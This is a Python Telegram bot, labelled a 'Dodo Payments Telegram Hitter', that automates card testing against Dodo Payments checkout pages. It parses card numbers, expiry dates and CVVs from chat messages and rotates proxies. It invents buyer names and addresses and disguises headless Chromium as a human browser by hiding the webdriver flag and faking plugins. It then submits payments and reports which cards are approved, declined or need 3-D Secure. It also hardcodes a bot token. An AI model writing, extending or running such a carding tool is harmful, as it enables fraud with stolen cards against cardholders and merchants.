#!/usr/bin/env python3
"""
Dodo Payments Telegram Hitter
FULLY COMPATIBLE WITH CURRENT DODO CHECKOUTS
- Classic single page
- Two-step (Contact → Continue → Card)
- Elements / iframe card fields
- Fixed Google Places address dropdown blocking Continue button
"""

import asyncio
import base64
import json
import logging
import os
import random
import re
import time
from concurrent.futures import ThreadPoolExecutor
from typing import Optional, Dict, Any, Tuple

from playwright.async_api import async_playwright, Page, Browser
import telebot
from telebot import apihelper
from telebot.types import Message

# ────────────────────────────────────────────────
# CONFIG
# ────────────────────────────────────────────────
BOT_TOKEN = "9113937229:AAFPW_AzD6WTp_zFtv9CJ3Lo-7MLvBVIdMA"
PROXY_DB = "proxy_pool.json"

apihelper.SESSION_TIME_TO_LIVE = 5 * 60

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s - %(levelname)s - %(message)s",
    datefmt="%H:%M:%S"
)
log = logging.getLogger("dodo")

executor = ThreadPoolExecutor(max_workers=3)

# ────────────────────────────────────────────────
# PROXY MANAGER
# ────────────────────────────────────────────────
def load_proxies():
    if not os.path.exists(PROXY_DB): return []
    try:
        with open(PROXY_DB, "r") as f: return json.load(f)
    except Exception: return []

def save_proxies(proxies):
    with open(PROXY_DB, "w") as f: json.dump(proxies, f, indent=4)

def get_random_proxy():
    proxies = load_proxies()
    return random.choice(proxies) if proxies else None

def format_proxy_for_playwright(proxy_url):
    if not proxy_url: return None
    try:
        if "@" in proxy_url:
            scheme, rest = proxy_url.split("://")
            auth, server = rest.split("@")
            user, pwd = auth.split(":")
            return {"server": f"{scheme}://{server}", "username": user, "password": pwd}
        else:
            return {"server": proxy_url}
    except Exception:
        return None

async def test_proxy(proxy_url):
    proxy_dict = format_proxy_for_playwright(proxy_url)
    if not proxy_dict: return False, "Invalid format"
    try:
        async with async_playwright() as p:
            browser = await p.chromium.launch(headless=True, args=["--no-sandbox"])
            context = await browser.new_context(proxy=proxy_dict)
            page = await context.new_page()
            await page.goto("http://ip-api.com/json", timeout=10000)
            content = await page.inner_text("body")
            await browser.close()
            if "query" in content: return True, "Working"
            return False, "Blocked"
    except Exception as e:
        return False, str(e)[:50]

# ────────────────────────────────────────────────
# IDENTITY POOLS
# ────────────────────────────────────────────────
FIRST_NAMES = ["James","Olivia","Liam","Emma","Noah","Ava","Mateo","Sofia","Lucas","Isabella","Arjun","Priya","Omar","Fatima","Hiro","Yuki","Luca","Giulia","Pierre","Chloe","Wei","Mei","Raj","Ananya","Carlos","Elena","Ethan","Mia","Benjamin","Charlotte"]
LAST_NAMES = ["Smith","Johnson","Williams","Brown","Garcia","Martinez","Lee","Kim","Patel","Sharma","Ali","Hassan","Tanaka","Sato","Rossi","Ferrari","Dubois","Laurent","Müller","Schmidt","Singh","Chen","Rodriguez","Nguyen","Wilson","Anderson","Taylor","Thomas","Moore","Jackson"]
EMAIL_DOMAINS = ["gmail.com","outlook.com","proton.me","yahoo.com","icloud.com"]

COUNTRY_NAMES = {"US":"United States","GB":"United Kingdom","CA":"Canada","DE":"Germany","FR":"France","IN":"India","AU":"Australia"}
PHONE_PREFIX = {"US":"+1","CA":"+1","GB":"+44","DE":"+49","FR":"+33","IN":"+91","AU":"+61"}

COUNTRY_DATA = {
    "US": {"name":"United States","cities":["New York","Los Angeles","Chicago","Houston","Phoenix","Philadelphia","San Antonio","San Diego","Dallas","San Jose"],"states":["NY","CA","TX","FL","IL","PA","OH","GA","NC","MI","NJ","VA","WA","AZ","MA","TN","IN","MO","MD","WI"],"postal_fmt":"us_zip"},
    "GB": {"name":"United Kingdom","cities":["London","Manchester","Birmingham","Leeds","Liverpool","Glasgow","Edinburgh","Bristol","Sheffield","Newcastle"],"states":["Greater London","Greater Manchester","West Midlands","West Yorkshire","Merseyside","Tyne and Wear","South Yorkshire"],"postal_fmt":"uk_postcode"},
    "CA": {"name":"Canada","cities":["Toronto","Vancouver","Montreal","Calgary","Ottawa","Edmonton","Winnipeg","Quebec City","Hamilton","Halifax"],"states":["ON","QC","BC","AB","MB","SK","NS","NB","NL","PE"],"postal_fmt":"ca_postal"},
    "DE": {"name":"Germany","cities":["Berlin","Munich","Hamburg","Frankfurt","Cologne","Stuttgart","Düsseldorf","Dortmund","Essen","Leipzig"],"states":["Berlin","Bayern","Hamburg","Hessen","Nordrhein-Westfalen","Baden-Württemberg","Niedersachsen","Sachsen"],"postal_fmt":"de_plz"},
    "FR": {"name":"France","cities":["Paris","Lyon","Marseille","Toulouse","Nice","Nantes","Strasbourg","Montpellier","Bordeaux","Lille"],"states":["Île-de-France","Auvergne-Rhône-Alpes","Occitanie","Nouvelle-Aquitaine","Hauts-de-France","Grand Est"],"postal_fmt":"fr_code"},
    "IN": {"name":"India","cities":["Mumbai","Delhi","Bangalore","Chennai","Hyderabad","Pune","Kolkata","Ahmedabad","Jaipur","Surat"],"states":["MH","DL","KA","TN","TS","GJ","WB","RJ","UP","KL"],"postal_fmt":"in_pin"},
    "AU": {"name":"Australia","cities":["Sydney","Melbourne","Brisbane","Perth","Adelaide","Gold Coast","Canberra","Newcastle","Wollongong","Hobart"],"states":["NSW","VIC","QLD","WA","SA","ACT","TAS","NT"],"postal_fmt":"au_postcode"},
}

def generate_postal(country: str) -> str:
    fmt = COUNTRY_DATA.get(country, {}).get("postal_fmt", "us_zip")
    if fmt == "us_zip": return f"{random.randint(10000, 99999)}"
    if fmt == "uk_postcode":
        L = "ABCDEFGHJKLMNPRSTUVWXYZ"; L2 = "ABDEFGHJLNPQRSTUWXYZ"
        return f"{random.choice(L)}{random.randint(1,9)}{random.choice(L)} {random.randint(1,9)}{random.choice(L2)}{random.choice(L2)}"
    if fmt == "ca_postal":
        L = "ABCEGHJKLMNPRSTVXY"; L2 = "ABCEGHJKLMNPRSTVWXYZ"
        return f"{random.choice(L)}{random.randint(0,9)}{random.choice(L2)} {random.randint(0,9)}{random.choice(L2)}{random.randint(0,9)}"
    if fmt == "de_plz": return f"{random.randint(10000, 99999)}"
    if fmt == "fr_code": return f"{random.randint(0, 99999):05d}"
    if fmt == "in_pin": return f"{random.randint(100000, 999999)}"
    if fmt == "au_postcode": return f"{random.randint(1000, 9999)}"
    return f"{random.randint(10000, 99999)}"

def generate_identity(country: str = "US") -> Dict[str, str]:
    first = random.choice(FIRST_NAMES)
    last  = random.choice(LAST_NAMES)
    digits = random.randint(10, 9999)
    email = f"{first.lower()}.{last.lower()}{digits}@{random.choice(EMAIL_DOMAINS)}"
    # Use a simple street that is less likely to trigger strong Google suggestions
    street = f"{random.randint(100,9999)} {random.choice(['Oak','Maple','Cedar','Pine','Elm','Lake','Hill','Park'])} {random.choice(['St','Ave','Rd','Dr','Ln'])}"
    data = COUNTRY_DATA.get(country, COUNTRY_DATA["US"])
    return {
        "first": first, "last": last, "full_name": f"{first} {last}",
        "email": email, "street": street,
        "city": random.choice(data["cities"]),
        "state": random.choice(data["states"]),
        "postal": generate_postal(country),
        "country": country
    }

def parse_message(text: str) -> Tuple[Optional[Dict], Optional[str]]:
    text = text.strip()
    url_match = re.search(r'https?://[^\s<>"\']+', text)
    if not url_match: return None, "No checkout URL found"
    url = url_match.group(0).rstrip(".,;)")
    card_match = re.search(r'\b(\d[\d \-]{11,22}\d)\b', text)
    if not card_match: return None, "No card number found"
    card = re.sub(r'\D', '', card_match.group(1))
    if not (13 <= len(card) <= 19): return None, f"Card length invalid ({len(card)})"
    rest = text.replace(card_match.group(1), " ")
    month = year = None
    exp_match = re.search(r'\b(\d{1,2})\s*[/\-\s]\s*(\d{2,4})\b', rest)
    if exp_match:
        month = exp_match.group(1).zfill(2)
        y = exp_match.group(2)
        year = y if len(y) == 4 else "20" + y
    else:
        for t in re.findall(r'\b(\d{1,4})\b', rest):
            if month is None and 1 <= int(t) <= 12: month = t.zfill(2)
            elif year is None and ((len(t)==4 and 2020<=int(t)<=2040) or (len(t)==2 and 20<=int(t)<=40)):
                year = t if len(t)==4 else "20" + t
    cvv = None
    consumed = {month, year, year[-2:] if year else None}
    for tok in re.findall(r'\b(\d{3,4})\b', rest):
        if tok not in consumed and tok != card[-4:]:
            cvv = tok
            break
    email_match = re.search(r'[\w.\-]+@[\w.\-]+\.\w+', text)
    email = email_match.group(0) if email_match else None
    if not month or not year or not cvv:
        return None, f"Missing fields — month={month} year={year} cvv={cvv}"
    return {"url":url,"card":card,"month":month,"year":year,"cvv":cvv,"email":email}, None

# ────────────────────────────────────────────────
# PLAYWRIGHT HELPERS
# ────────────────────────────────────────────────
async def human_type(locator, text: str):
    await locator.click(timeout=4000)
    await locator.fill("")
    for ch in str(text):
        await locator.type(ch, delay=random.randint(40, 80))

async def find_first_visible(page: Page, selectors: list, timeout: int = 2500):
    for sel in selectors:
        try:
            loc = page.locator(sel).first
            if await loc.is_visible(timeout=timeout):
                return loc
        except Exception:
            continue
    return None

async def find_first_visible_any_frame(page: Page, selectors: list, timeout: int = 2500):
    loc = await find_first_visible(page, selectors, timeout)
    if loc:
        return page.main_frame, loc
    for frame in page.frames:
        if frame == page.main_frame:
            continue
        for sel in selectors:
            try:
                loc = frame.locator(sel).first
                if await loc.is_visible(timeout=timeout):
                    return frame, loc
            except Exception:
                continue
    return None, None

async def fill_any_frame_human(page: Page, selectors: list, value: str, timeout: int = 6000) -> bool:
    frame, loc = await find_first_visible_any_frame(page, selectors, timeout)
    if not loc:
        return False
    try:
        tag = await loc.evaluate("el => el.tagName.toLowerCase()")
        if tag == "select":
            try:
                await loc.select_option(label=value)
            except Exception:
                await loc.select_option(value=value)
        else:
            await human_type(loc, value)
        return True
    except Exception:
        return False

async def close_address_dropdown(page: Page):
    """Force close Google Places / Radix dropdown that blocks Continue button"""
    try:
        # Press Escape multiple times
        await page.keyboard.press("Escape")
        await asyncio.sleep(0.3)
        await page.keyboard.press("Escape")
        await asyncio.sleep(0.3)

        # Click somewhere safe (the Total section on the left)
        try:
            await page.locator("text=Total").first.click(timeout=1000)
        except Exception:
            pass

        # Click "Enter manually" if it exists
        try:
            manual = page.locator('text=Enter manually').first
            if await manual.is_visible(timeout=800):
                await manual.click()
                await asyncio.sleep(0.4)
        except Exception:
            pass

        # Final Escape
        await page.keyboard.press("Escape")
        await asyncio.sleep(0.4)
    except Exception as e:
        log.warning(f"close_address_dropdown: {e}")

async def set_country(page: Page, code: str) -> bool:
    country_sels = [
        'select[autocomplete="country"]',
        'select[name*="country" i]',
        'select[id*="country" i]',
        'select[data-testid*="country" i]'
    ]
    frame, loc = await find_first_visible_any_frame(page, country_sels, 3000)
    if not loc:
        return False
    label = COUNTRY_NAMES.get(code, code)
    try:
        await loc.select_option(label=label)
        return True
    except Exception:
        pass
    try:
        await loc.select_option(value=code)
        return True
    except Exception:
        pass
    return False

async def has_visible_error(page: Page) -> bool:
    error_sels = [
        '[role="alert"]', '[class*="error" i]', '[class*="decline" i]',
        '[class*="invalid" i]', '[class*="failed" i]', '[data-testid*="error" i]',
        '.Toastify__toast--error', '[class*="alert-danger" i]', '[class*="payment-error" i]'
    ]
    for frame in page.frames:
        for sel in error_sels:
            try:
                loc = frame.locator(sel).first
                if await loc.is_visible(timeout=400):
                    txt = (await loc.inner_text()).lower()
                    if any(w in txt for w in ["declin","fail","invalid","error","insufficient","not author","do not honor","card was"]):
                        return True
            except Exception:
                continue
    return False

# ────────────────────────────────────────────────
# MODE DETECTION
# ────────────────────────────────────────────────
async def detect_mode(page: Page) -> str:
    card_sels = [
        'input[autocomplete="cc-number"]',
        'input[data-elements-stable-field-name="cardNumber"]',
        'input[name*="cardnumber" i]',
        'input[placeholder*="card number" i]',
        'input[placeholder*="Card number" i]',
        'input[inputmode="numeric"][maxlength="19"]',
        'input[inputmode="numeric"][maxlength="16"]',
    ]
    frame, loc = await find_first_visible_any_frame(page, card_sels, 2000)
    if loc:
        if frame != page.main_frame and ("stripe" in frame.url.lower() or "elements" in frame.url.lower()):
            return "elements"
        return "classic"

    continue_sels = [
        'button:has-text("Continue to Payment")',
        'button:has-text("Continue")',
        'button#step1',
        'button[type="submit"]',
    ]
    _, cont = await find_first_visible_any_frame(page, continue_sels, 2000)
    if cont:
        return "two_step"
    return "classic"

# ────────────────────────────────────────────────
# FILL FUNCTIONS
# ────────────────────────────────────────────────
async def fill_contact_and_address(page: Page, identity: dict):
    log.info("Filling Contact + Address...")

    # Email
    email_sels = [
        'input[type="email"]',
        'input[autocomplete="email"]',
        'input[name*="email" i]',
        'input[placeholder*="email" i]',
    ]
    await fill_any_frame_human(page, email_sels, identity["email"], timeout=4000)

    # Full Name
    name_sels = [
        'input[autocomplete="name"]',
        'input[name*="name" i]:not([name*="card"])',
        'input[placeholder*="Full Name" i]',
        'input[placeholder*="Name" i]',
    ]
    await fill_any_frame_human(page, name_sels, identity["full_name"], timeout=4000)

    # Country
    await set_country(page, identity.get("country", "US"))
    await asyncio.sleep(0.6)

    # Address (critical part)
    street_sels = [
        'input[autocomplete="address-line1"]',
        'input[name*="address" i]:not([name*="email"])',
        'input[placeholder*="Address" i]',
        'input[placeholder*="Street" i]',
        'input[placeholder*="Billing address" i]',
    ]
    
    # Fill address carefully
    frame, addr_loc = await find_first_visible_any_frame(page, street_sels, 4000)
    if addr_loc:
        await human_type(addr_loc, identity["street"])
        await asyncio.sleep(1.2)  # let Google suggestions appear

        # CRITICAL: close the dropdown immediately
        await close_address_dropdown(page)
        await asyncio.sleep(0.5)

        # Sometimes "Enter manually" is needed
        try:
            manual = page.locator('text=Enter manually').first
            if await manual.is_visible(timeout=1000):
                await manual.click()
                await asyncio.sleep(0.5)
        except Exception:
            pass

    # Postal
    postal_sels = [
        'input[autocomplete="postal-code"]',
        'input[name*="zip" i]',
        'input[name*="postal" i]',
        'input[placeholder*="zip" i]',
        'input[placeholder*="postal" i]',
    ]
    await fill_any_frame_human(page, postal_sels, identity["postal"], timeout=3000)

    # City / State (optional)
    await fill_any_frame_human(page, ['input[autocomplete="address-level2"]', 'input[name*="city" i]'], identity["city"], timeout=1500)
    await fill_any_frame_human(page, ['input[autocomplete="address-level1"]', 'select[name*="state" i]', 'input[name*="state" i]'], identity["state"], timeout=1500)

    # Final close just in case
    await close_address_dropdown(page)

async def fill_card_fields(page: Page, card: str, month: str, year: str, cvv: str) -> bool:
    log.info("Filling Card fields...")

    card_sels = [
        'input[autocomplete="cc-number"]',
        'input[data-elements-stable-field-name="cardNumber"]',
        'input[name*="cardnumber" i]',
        'input[name*="card" i][name*="number" i]',
        'input[placeholder*="card number" i]',
        'input[placeholder*="Card number" i]',
        'input[inputmode="numeric"][maxlength="19"]',
        'input[inputmode="numeric"][maxlength="16"]',
        'input[data-testid*="cardNumber" i]',
    ]

    card_ok = False
    for attempt in range(7):
        card_ok = await fill_any_frame_human(page, card_sels, card, timeout=5000)
        if card_ok:
            break
        log.info(f"Card field not ready, retry {attempt+1}/7...")
        await asyncio.sleep(1.6)

    if not card_ok:
        return False

    # Expiry
    exp_sels = [
        'input[autocomplete="cc-exp"]',
        'input[data-elements-stable-field-name="cardExpiry"]',
        'input[placeholder*="MM" i]',
        'input[placeholder*="Expiry" i]',
        'input[name*="expir" i]',
    ]
    exp_value = f"{month}/{year[-2:]}"
    await fill_any_frame_human(page, exp_sels, exp_value, timeout=4000)

    # CVV
    cvv_sels = [
        'input[autocomplete="cc-csc"]',
        'input[data-elements-stable-field-name="cardCvc"]',
        'input[placeholder*="CVC" i]',
        'input[placeholder*="CVV" i]',
        'input[name*="cvv" i]',
        'input[name*="cvc" i]',
    ]
    await fill_any_frame_human(page, cvv_sels, cvv, timeout=4000)
    return True

# ────────────────────────────────────────────────
# MAIN HITTER
# ────────────────────────────────────────────────
async def hit_checkout(data: Dict[str, str]) -> Dict[str, Any]:
    url = data["url"]
    card = data["card"]
    month = data["month"]
    year = data["year"]
    cvv = data["cvv"]
    forced_email = data.get("email")

    result = {
        "status": "ERROR", "url": url, "snippet": "", "screenshot_b64": None,
        "mode": "unknown", "identity": {}, "country": "US", "error": None, "proxy": "None"
    }

    proxy_url = get_random_proxy()
    proxy_dict = format_proxy_for_playwright(proxy_url)
    if proxy_dict:
        result["proxy"] = proxy_url

    browser: Optional[Browser] = None
    try:
        async with async_playwright() as p:
            browser = await p.chromium.launch(
                headless=True,
                args=[
                    "--disable-blink-features=AutomationControlled",
                    "--no-sandbox",
                    "--disable-dev-shm-usage",
                    "--disable-infobars",
                    "--window-size=1280,900",
                    "--disable-gpu",
                ]
            )
            context = await browser.new_context(
                viewport={"width": 1280, "height": 900},
                user_agent="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
                locale="en-US",
                timezone_id="America/New_York",
                proxy=proxy_dict
            )
            await context.add_init_script("""
                Object.defineProperty(navigator, 'webdriver', { get: () => undefined });
                Object.defineProperty(navigator, 'plugins', { get: () => [1,2,3,4,5] });
                Object.defineProperty(navigator, 'languages', { get: () => ['en-US','en'] });
                window.chrome = { runtime: {} };
            """)
            page = await context.new_page()

            log.info(f"Hitting {url} via proxy: {proxy_url if proxy_url else 'Direct'}")
            await page.goto(url, wait_until="domcontentloaded", timeout=60000)
            await asyncio.sleep(3.5)

            identity = generate_identity("US")
            if forced_email:
                identity["email"] = forced_email
            result["identity"] = identity
            log.info("Identity generated.")

            mode = await detect_mode(page)
            result["mode"] = mode
            log.info(f"Detected mode: {mode}")

            await fill_contact_and_address(page, identity)
            await asyncio.sleep(1.0)

            if mode == "two_step":
                log.info("Two-step flow → closing dropdowns + clicking Continue...")
                await close_address_dropdown(page)
                await asyncio.sleep(0.6)

                continue_sels = [
                    'button:has-text("Continue to Payment")',
                    'button:has-text("Continue")',
                    'button#step1',
                    'button[type="submit"]',
                ]

                clicked = False
                for sel in continue_sels:
                    try:
                        btn = page.locator(sel).first
                        if await btn.is_visible(timeout=2000):
                            # Force click to bypass any remaining overlays
                            await btn.click(force=True, timeout=8000)
                            clicked = True
                            log.info(f"Continue clicked with selector: {sel}")
                            break
                    except Exception as e:
                        log.warning(f"Continue attempt failed ({sel}): {e}")
                        continue

                if not clicked:
                    # Last resort
                    try:
                        await page.locator('button#step1').click(force=True, timeout=5000)
                        clicked = True
                    except Exception:
                        pass

                if clicked:
                    await asyncio.sleep(4.8)  # wait for card section
                else:
                    log.warning("Could not click Continue button")

            # Fill card
            card_filled = await fill_card_fields(page, card, month, year, cvv)
            if not card_filled:
                result["error"] = "Card field not found after all retries"
                result["screenshot_b64"] = base64.b64encode(await page.screenshot(full_page=True)).decode()
                return result

            log.info("Card filled successfully")

            # Submit
            log.info("Submitting Payment...")
            submit_sels = [
                'button[type="submit"]:visible',
                'button:has-text("Pay"):visible',
                'button:has-text("Complete"):visible',
                'button:has-text("Pay now"):visible',
                'button:has-text("Confirm"):visible',
                'button[id*="pay" i]:visible',
            ]
            original_url = page.url
            submit_loc = await find_first_visible(page, submit_sels, 2500)
            if submit_loc:
                await submit_loc.click(force=True)
            else:
                _, sub_loc = await find_first_visible_any_frame(page, submit_sels, 2000)
                if sub_loc:
                    await sub_loc.click(force=True)
                else:
                    await page.keyboard.press("Enter")

            # Result polling
            status = "UNKNOWN"
            snippet = ""
            for i in range(18):
                await asyncio.sleep(0.5 if i == 0 else 1.1)
                try:
                    bodies = []
                    for fr in page.frames:
                        try:
                            bodies.append(await fr.inner_text("body"))
                        except Exception:
                            pass
                    body = " ".join(bodies).lower()
                except Exception:
                    body = ""
                snippet = body[:900]
                current_url = page.url

                for frame in page.frames:
                    furl = frame.url.lower()
                    if any(k in furl for k in ["3ds", "acs", "challenge", "verified", "secure"]):
                        status = "3DS_REQUIRED"
                        break
                    try:
                        if await frame.locator('input[placeholder*="otp" i], input[placeholder*="code" i]').count() > 0:
                            status = "3DS_REQUIRED"
                            break
                    except Exception:
                        pass
                if status == "3DS_REQUIRED":
                    break

                if await has_visible_error(page):
                    status = "DECLINED"
                    break
                if any(w in body for w in ["success", "approved", "thank you", "confirmed", "order received", "payment complete", "transaction successful"]):
                    status = "APPROVED"
                    break
                if current_url != original_url and "checkout" not in current_url.lower() and "session" not in current_url.lower():
                    status = "APPROVED"
                    break

            result["status"] = status
            result["url"] = page.url
            result["snippet"] = snippet
            result["screenshot_b64"] = base64.b64encode(await page.screenshot(full_page=True)).decode()

    except Exception as e:
        result["error"] = str(e)
        result["status"] = "ERROR"
        if browser:
            try:
                pages = browser.contexts[0].pages if browser.contexts else []
                if pages:
                    result["screenshot_b64"] = base64.b64encode(await pages[0].screenshot(full_page=True)).decode()
            except Exception:
                pass
    finally:
        if browser:
            await browser.close()
    return result

# ────────────────────────────────────────────────
# TELEGRAM BOT
# ────────────────────────────────────────────────
bot = telebot.TeleBot(BOT_TOKEN, parse_mode="HTML")

@bot.message_handler(commands=["start", "help"])
def cmd_start(message: Message):
    bot.reply_to(message, "<b>Dodo Hitter (Fully Compatible)</b>\n\nSend:\n<code>url card|mm|yyyy|cvv</code>\n\nHandles:\n• Classic\n• Two-step + Google address dropdown\n• Elements iframes")

@bot.message_handler(commands=["setproxy"])
def cmd_setproxy(message: Message):
    msg = bot.reply_to(message, "⚙️ Send proxy: <code>http://user:pass@ip:port</code>")
    bot.register_next_step_handler(msg, process_proxy_input)

def process_proxy_input(message: Message):
    if message.text == "/cancel":
        return bot.reply_to(message, "❌ Cancelled.")
    proxy_url = message.text.strip()
    if not proxy_url.startswith("http") and not proxy_url.startswith("socks"):
        return bot.reply_to(message, "❌ Invalid format.")
    status_msg = bot.reply_to(message, f"⏳ Testing proxy...")
    fut = executor.submit(lambda: asyncio.run(test_proxy(proxy_url)))
    def _callback(fut):
        try:
            is_working, reason = fut.result()
        except Exception as e:
            is_working, reason = False, str(e)
        if is_working:
            proxies = load_proxies()
            if proxy_url not in proxies:
                proxies.append(proxy_url)
                save_proxies(proxies)
            bot.edit_message_text(f"✅ Working! Total: {len(proxies)}", message.chat.id, status_msg.message_id)
        else:
            bot.edit_message_text(f"❌ Failed: {reason}", message.chat.id, status_msg.message_id)
    fut.add_done_callback(_callback)

@bot.message_handler(commands=["showproxies"])
def cmd_showproxies(message: Message):
    proxies = load_proxies()
    if not proxies:
        return bot.reply_to(message, "No proxies yet.")
    text = f"🌐 <b>Proxies ({len(proxies)})</b>\n\n" + "\n".join([f"<code>{p}</code>" for p in proxies])
    bot.reply_to(message, text[:4000])

def _run_hit(parsed: dict) -> dict:
    return asyncio.run(hit_checkout(parsed))

@bot.message_handler(func=lambda m: True)
def handle_message(message: Message):
    parsed, err = parse_message(message.text or "")
    if err:
        return bot.reply_to(message, f"❌ {err}")

    status_msg = bot.reply_to(message, f"⏳ Hitting … <code>•••• {parsed['card'][-4:]}</code>")

    def _callback(fut):
        try:
            result = fut.result()
        except Exception as e:
            return bot.edit_message_text(f"❌ Error: {e}", message.chat.id, status_msg.message_id)

        status = result["status"]
        mode = result.get("mode", "?")
        ident = result.get("identity", {})
        emoji = {"APPROVED":"✅","DECLINED":"❌","3DS_REQUIRED":"🔐","UNKNOWN":"❓","ERROR":"💥"}.get(status, "•")

        text_out = (
            f"{emoji} <b>{status}</b>\n"
            f"Mode: <code>{mode}</code>\n"
            f"Card: •••• {parsed['card'][-4:]}\n"
            f"Email: {ident.get('email','')}\n"
        )
        if result.get("error"):
            text_out += f"Error: {result['error']}\n"
        bot.edit_message_text(text_out, message.chat.id, status_msg.message_id)

        if result.get("screenshot_b64"):
            import io
            photo = io.BytesIO(base64.b64decode(result["screenshot_b64"]))
            photo.name = "result.png"
            bot.send_photo(message.chat.id, photo, caption=f"{status} | {mode}")

    fut = executor.submit(_run_hit, parsed)
    fut.add_done_callback(_callback)

if __name__ == "__main__":
    log.info("Dodo Hitter bot starting (Fully Compatible)...")
    while True:
        try:
            bot.infinity_polling(timeout=60, long_polling_timeout=60, none_stop=True)
        except Exception as e:
            time.sleep(5)
